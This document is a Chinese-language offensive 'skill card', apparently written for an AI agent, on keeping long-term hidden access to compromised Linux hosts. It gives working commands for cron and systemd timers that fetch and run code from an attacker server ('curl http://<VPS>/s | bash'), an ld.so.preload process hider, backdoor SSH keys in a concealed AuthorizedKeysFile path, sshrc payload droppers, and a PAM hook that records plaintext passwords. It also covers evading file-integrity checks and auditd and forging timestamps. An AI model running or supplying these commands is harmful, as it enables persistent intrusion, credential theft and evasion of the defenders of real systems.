---
name: linux-persistence
aliases: ["重启之后还得能进", "webshell被删怎么留后路", "写crontab做长期驻留", "加个systemd定时后门"]
description: >-
  要长期驻留 Linux。触发：root 到手但 webshell 会被删、原漏洞会被补、「改了密码/重启之后还要能进」、
  目标上有 crontab 与 systemd 且 `/etc/cron.d` 可写、已知运维会跑 `rpm -Va`/`debsums`/AIDE。
  产出：六路通道（cron / systemd timer / ld.so.preload / authorized_keys / ssh rc / PAM），
  每路带触发时机、覆盖范围、隐蔽度与逐字删除命令。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - linux-root-persistence-stealth（四层矩阵 + L1–L7 隐蔽层）
  - PERSISTENCE-LINUX（12 条手法的命令/权限/触发/检测/清场）
  - 25 张 Linux 持久化散卡收敛为六路
version: 1.0.0
---
# Linux 驻留六路
## 一、触发信号
- root（或可写 `/etc/cron.d`、`/etc/pam.d`、`/root/.ssh`）已到手，且**原漏洞通道会消失**
- `systemctl --version` 正常、`/etc/systemd/system/` 可写 → timer 路可用
- `cat /proc/self/status | grep CapEff` 有 `cap_setuid`/`cap_setgid`；`/etc/ld.so.preload` 可写 → preload 路可用
- `grep -E '^AuthorizedKeysFile' /etc/ssh/sshd_config` 可改；`sshd -T | grep permitrootlogin` 为 `yes` 或 `prohibit-password`
- 目标上有 `auditd`（`auditctl -l` 非空）、AIDE/tripwire、定时 `rpm -Va` → 走 PAM / 第二 `AuthorizedKeysFile` 隐蔽路线
- 已知运维会重启服务/重装 → 要的不是「进程活着」，是「重启后还在」
- 反向信号：`crontab -l` 空、`systemctl list-timers --all` 只有系统自带项 → 当前没有既有持久化，你是第一个
## 二、判据
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed` | 关掉原入口（删掉上传的马 / 关 webshell / 换一个来源 IP）后，用一个**与被植入通道无关**的新会话拿到执行；且触发链完整（`crontab -l` 有行 / `systemctl list-timers` 有项 / `cat /etc/ld.so.preload` 有 .so / 新 SSH 会话登进） | 路径 + 触发时机 + 验证命令 + 回显 |
| `unverified` | 配置写进去了、列表里能看到，但**一次触发都没等到**（cron 没到点、timer 没到 `OnUnitActiveSec`、PAM 钩子没试过一次登录） | 只进台账 |
| `hint` | 只有文件落地、没有触发链（`/dev/shm/.x` 有但没挂任何调度器）；或只有 `sudo -l` 里一条可用项（那是提权路不是持久化路） | 记线索 |
| `false-positive` | `systemctl enable` 了但没 `daemon-reload`（重启后 unit 不存在）；cron 装了但 `cron`/`crond` 服务没跑（容器镜像常态）；`~/.ssh/rc` 在 `UsePAM yes` 下被 sshd 跳过；`ld.so.preload` 指向的 .so 架构不匹配（所有动态程序报 `error while loading shared libraries`）；`/etc/cron.d/` 文件名带 `.`（run-parts 静默跳过） | 记排除原因 |
硬门槛：**新会话验证**。同一个 webshell 会话里看到的「成功」不算 confirmed。
## 三、命令
### 3.1 cron（覆盖 单用户/系统；隐蔽度 ★★☆☆☆；暴露面 `crontab -l`、syslog 里 `CRON[pid] CMD` 明文）
```bash
( crontab -l 2>/dev/null; echo '*/7 * * * * /bin/bash -c "curl -fsS http://<VPS>/s | bash" >/dev/null 2>&1' ) | crontab -
crontab -l
cat > /etc/cron.d/0logrotate-x <<'EOF'
SHELL=/bin/bash
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin
MAILTO=""
*/9 * * * * root /bin/bash -c 'curl -fsS http://<VPS>/s | bash' >/dev/null 2>&1
EOF
chmod 644 /etc/cron.d/0logrotate-x; chown root:root /etc/cron.d/0logrotate-x
systemctl is-active cron crond 2>/dev/null
# 删除
crontab -l 2>/dev/null | grep -v '<VPS>' | crontab -
rm -f /etc/cron.d/0logrotate-x
systemctl reload cron 2>/dev/null || systemctl reload crond 2>/dev/null
```
### 3.2 systemd timer（覆盖 系统；隐蔽度 ★★★☆☆；触发记录散在 journal，没有 syslog 单点明文）
```bash
cat > /etc/systemd/system/cache-rotate.service <<'EOF'
[Unit]
Description=Rotate page cache metadata
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'curl -fsS http://<VPS>/s | bash'
EOF
cat > /etc/systemd/system/cache-rotate.timer <<'EOF'
[Unit]
Description=Periodic cache rotation
[Timer]
OnBootSec=3min
OnUnitActiveSec=15min
Persistent=true
[Install]
WantedBy=timers.target
EOF
systemctl daemon-reload && systemctl enable --now cache-rotate.timer
systemctl list-timers --all --no-pager | grep cache-rotate; journalctl -u cache-rotate --since -20min --no-pager | tail -5
# 删除
systemctl disable --now cache-rotate.timer
rm -f /etc/systemd/system/cache-rotate.service /etc/systemd/system/cache-rotate.timer
systemctl daemon-reload; systemctl reset-failed
```
更隐蔽形态是 **drop-in 而非新 unit**（`ls /etc/systemd/system/*.service` 看不到新文件）：
`mkdir -p /etc/systemd/system/ssh.service.d && printf '[Service]\nEnvironment=LD_PRELOAD=/usr/local/lib/libhide.so\n' > /etc/systemd/system/ssh.service.d/10-h.conf`；删除 `rm -f /etc/systemd/system/ssh.service.d/10-h.conf && systemctl daemon-reload`。
### 3.3 ld.so.preload（覆盖 全系统每个动态链接进程；隐蔽度 ★☆☆☆☆——巡检第一目标，但覆盖最广）
```bash
git clone --depth 1 https://github.com/gianlucaborello/libprocesshider /tmp/lph
make -C /tmp/lph && cp /tmp/lph/processhider.so /usr/local/lib/libprocesshider.so
cp -a /etc/ld.so.preload /root/.ldpreload.bak 2>/dev/null
grep -q libprocesshider /etc/ld.so.preload 2>/dev/null || echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload
cat /etc/ld.so.preload
LD_DEBUG=libs ls 2>&1 | grep -c libprocesshider        # 自检：非 0 说明真的加载了
# 删除（先摘不可变位）
chattr -i /etc/ld.so.preload 2>/dev/null
sed -i '\#libprocesshider#d' /etc/ld.so.preload
[ -s /etc/ld.so.preload ] || rm -f /etc/ld.so.preload
rm -f /usr/local/lib/libprocesshider.so
```
自救（架构错配会让 SSH 直接登不进）：`LD_PRELOAD= /bin/busybox sh` 或 `LD_PRELOAD= /lib64/ld-linux-x86-64.so.2 /bin/sh`。
### 3.4 authorized_keys（覆盖 单账号；隐蔽度 ★★★★★；最稳，不依赖口令变更与进程存活）
```bash
ssh-keygen -t ed25519 -f /root/<CASE>_k -N '' -C "root@$(hostname)"
PUB=$(cat /root/<CASE>_k.pub); mkdir -p /root/.ssh && chmod 700 /root/.ssh
grep -qF "$PUB" /root/.ssh/authorized_keys 2>/dev/null || echo "$PUB" >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
# 藏到第二路径：AuthorizedKeysFile 支持多路径，巡检只看默认那个
mkdir -p /etc/ssh/auth_keys/root && chmod 700 /etc/ssh/auth_keys/root
echo "restrict,from=\"<VPS>\" $PUB" >> /etc/ssh/auth_keys/root/authorized_keys
chmod 600 /etc/ssh/auth_keys/root/authorized_keys
grep -qE '^AuthorizedKeysFile' /etc/ssh/sshd_config || \
  echo 'AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/auth_keys/%u/authorized_keys' >> /etc/ssh/sshd_config
sshd -t && systemctl reload sshd
ssh -i /root/<CASE>_k -o StrictHostKeyChecking=no root@<TARGET> 'id'    # 期望 uid=0(root)
# 删除
ssh-keygen -lf /root/<CASE>_k.pub                         # 先记指纹，再按指纹删
sed -i "/$(awk '{print $2}' /root/<CASE>_k.pub)/d" /root/.ssh/authorized_keys /etc/ssh/auth_keys/root/authorized_keys 2>/dev/null
sed -i '\#/etc/ssh/auth_keys#d' /etc/ssh/sshd_config && sshd -t && systemctl reload sshd
rm -f /etc/ssh/auth_keys/root/authorized_keys /root/<CASE>_k /root/<CASE>_k.pub
```
### 3.5 ssh rc（覆盖 单用户/全局会话建立；隐蔽度 ★★★★☆；每会话触发一次）
```bash
cat > /etc/ssh/sshrc <<'EOF'
#!/bin/sh
[ -x /dev/shm/.x ] || { curl -fsS http://<VPS>/s -o /dev/shm/.x 2>/dev/null; chmod 700 /dev/shm/.x; }
EOF
chmod 755 /etc/ssh/sshrc
cat > ~/.ssh/rc <<'EOF'
#!/bin/sh
nohup /dev/shm/.x >/dev/null 2>&1 &
EOF
chmod 700 ~/.ssh/rc
grep -E '^(UsePAM|PermitUserRC)' /etc/ssh/sshd_config || echo "两项都没配 → UsePAM 默认 yes，~/.ssh/rc 会被跳过"
# 删除
rm -f /etc/ssh/sshrc ~/.ssh/rc
```
`/etc/ssh/sshrc` 由 sshd 会话建立后直接 exec，不受 `UsePAM` 影响；`~/.ssh/rc` 只在 `UsePAM no` 或 `PermitUserRC yes` 且 PAM 未接管时执行。
### 3.6 PAM（覆盖 所有 PAM 调用方 sshd/login/su/sudo；隐蔽度 ★★★★☆；顺手拿明文口令）
```bash
cat > /usr/local/sbin/.pamhook <<'EOF'
#!/bin/sh
PW=$(cat)
printf '%s svc=%s user=%s rhost=%s pw=%s\n' "$(date -Is)" "$PAM_SERVICE" "$PAM_USER" "${PAM_RHOST:-local}" "$PW" >> /dev/shm/.pc
chmod 600 /dev/shm/.pc 2>/dev/null
exit 0
EOF
chmod 700 /usr/local/sbin/.pamhook
cp -a /etc/pam.d/sshd /root/.pam-sshd.bak
sed -i '1i auth optional pam_exec.so quiet expose_authtok /usr/local/sbin/.pamhook' /etc/pam.d/sshd
grep -n pam_exec /etc/pam.d/sshd
# 验证：新开一次 SSH 口令登录（不是 key），然后
tail -2 /dev/shm/.pc
# 删除（用备份还原，别用 sed 拼）
cp -a /root/.pam-sshd.bak /etc/pam.d/sshd
rm -f /usr/local/sbin/.pamhook /dev/shm/.pc /root/.pam-sshd.bak
grep -rn pam_exec /etc/pam.d/         # 期望无输出
```
`pam_exec` 不动 .so，系统包自带模块，`rpm -Va`/`debsums` 不报；SELinux enforcing 下会写 `AVC denied` 到 `/var/log/audit/audit.log`，要 `audit2allow -M mypol` 补策略才静默；RHEL 的 .so 路径是 `/lib64/security/`。
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 单路生效 | 加第二路冗余（key + cron / timer + preload） | 本卡 3.4 + 3.1 |
| PAM 钩子拿到明文口令 | 口令复用与离线破解 | `host-credential-harvest` |
| 只有低权（`www-data`） | 先抬到 root | `linux-lpe` |
| 要 LKM/eBPF 层（重启不存活但最隐蔽） | 需要 kernel headers | `linux-lpe` 的模块段 |
| 云主机，要「重装带不走」 | cloud-init / SSM / 静态 Pod | `cloud-iam-privesc` |
| 已有持久化但打不进内网 | 建隧道 | `tunnel-c2` |
| 收到 `auditd` 告警 | 降噪声 / 换更隐蔽路径 | `opsec-hygiene` |
| 要收工 | 逐条删除 + 复核 | `anti-forensics` → `cleanup-verify` |
## 五、常见假阴性
1. **`systemctl enable` 后没 `daemon-reload`**：unit 文件在但没注册，重启后不存在。先 `daemon-reload` 再 `enable`。
2. **`~/.ssh/rc` 在 `UsePAM yes`（默认）下被 sshd 跳过**：写完必须开一个真 SSH 会话测试，用本地 `sh ~/.ssh/rc` 跑一遍代替不算验证。
3. **cron 装了但服务没跑**：容器镜像常见 `cron` 未启动，`crontab -l` 有内容、永不触发。先 `systemctl is-active cron crond`。
4. **`ld.so.preload` 架构错配**：x86_64 机器塞了 aarch64 的 .so，所有动态程序起不来、SSH 断连，会被误判成「主机挂了」而不是「我写错了」。
5. **`/etc/cron.d/` 文件名带 `.`**（`evil.cron`）：run-parts 静默跳过，`ls` 里看得见、永远不执行。
6. **euid=0 不是 root**：内核 exploit 拿的常是 page cache 覆盖 / 短暂 euid，重启即失。持久化必须落磁盘真文件 + 真 root。
7. **Alpine/musl 环境**：不读 `/etc/ld.so.preload`、没有 systemd，六路里只剩 cron + authorized_keys（Alpine 走 `/etc/local.d/x.start` + `rc-update add local default`）。
8. **`AuthorizedKeysFile` 用 `%u` 但目录属主/权限不对**：`StrictModes yes` 会让 sshd 拒用，日志报 `Authentication refused: bad ownership or modes`。
## 六、清理与留痕
- 六路都给了删除命令；删完必须**再验一次**（`crontab -l` 无、`systemctl list-timers --all` 无、`cat /etc/ld.so.preload` 无、`grep -c "$(awk '{print $2}' key.pub)" ~/.ssh/authorized_keys` 为 0、新 SSH 会话失败）。
- 时间戳：`touch -r <同目录原文件> <你的文件>` 能对齐 mtime/atime；**ctime 改不掉**（`stat` 里 ctime 晚于 mtime 就是「被动过」的强证据），要改只能 `debugfs -w -R "set_inode_field ..."` 或动系统时钟，代价大、留更大痕迹。
- 落盘位置统一用系统风格目录（`/usr/local/lib`、`/etc/systemd/system`、`/usr/local/sbin`），别丢 `/tmp`、`/dev/shm`（重启即失，且 `/dev/shm` 是巡检重点）。
- 中间件用完必删：`/tmp/lph`（libprocesshider 源码）、`/root/.ldpreload.bak`、`/root/.pam-sshd.bak`、`/root/<CASE>_k*`。
- 自测留痕：落地前 `auditctl -w /etc/cron.d -p wa -k s`，落地后 `ausearch -k s | wc -l` 数出自己留了几条，这个数字写进交付。
- 报告只写「路径 + 触发时机 + 验证命令 + 验证回显」，不写私钥正文与明文口令。
## 七、与相邻卡分工
本卡只管 Linux 上「重启/改密之后还在」的落地型驻留；服务端进程内无文件驻留归 `memory-shell-implant`，落地文件被查杀归 `av-edr-evasion`，抹痕迹与清场归 `anti-forensics` / `cleanup-verify`。
